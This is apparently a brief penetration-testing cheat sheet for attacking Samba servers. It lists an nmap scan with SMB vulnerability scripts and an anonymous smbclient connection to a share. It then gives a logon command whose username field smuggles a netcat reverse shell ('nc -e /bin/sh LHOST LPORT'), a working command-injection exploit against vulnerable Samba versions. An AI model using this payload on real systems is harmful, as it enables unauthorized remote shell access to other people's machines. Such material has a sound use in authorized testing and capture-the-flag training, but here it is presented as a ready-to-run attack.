### SAMBA

`nmap -T4 -sS -sC -Pn -A --script smb-vuln* ip`

**Log in anonymous:**

**Connect to client without user name or password:**

`smbclient //ip/tmp`

**Spin shell after logging in anonymous**

logon "./=`nohup nc -e /bin/sh LHOST LPORT"
